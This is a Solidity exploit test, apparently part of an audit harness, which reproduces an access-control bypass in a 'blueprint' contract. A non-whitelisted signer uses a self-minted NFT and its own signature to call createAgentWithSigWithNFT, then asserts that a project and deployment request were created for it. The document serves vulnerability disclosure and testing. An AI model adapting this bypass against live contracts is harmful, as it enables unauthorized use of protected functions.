// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L13_r1 is ExhibitHarness {
    uint256 private constant TOKEN_ID = 12345;
    bytes32 private constant PROJECT_ID = keccak256("bypass-project");
    string private constant PROPOSAL = "base64Proposal";
    string private constant SERVER_URL = "https://app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);

        (address attacker, bytes memory data) = _buildBypassCall();

        bool ok = _bypass("nonWhitelistedCreatesAgentViaSigNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should remain non-whitelisted");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request created");
        assertEq(blueprint.getLatestUserProjectID(attacker), PROJECT_ID, "project not created for attacker");
    }

    function _buildBypassCall() private returns (address attacker, bytes memory data) {
        uint256 pk = 0xB0B;
        attacker = vm.addr(pk);
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker already whitelisted");

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, TOKEN_ID);

        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJECT_ID, PROPOSAL, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        data = abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            PROJECT_ID,
            PROPOSAL,
            address(0),
            SERVER_URL,
            sig,
            TOKEN_ID
        );
    }
}
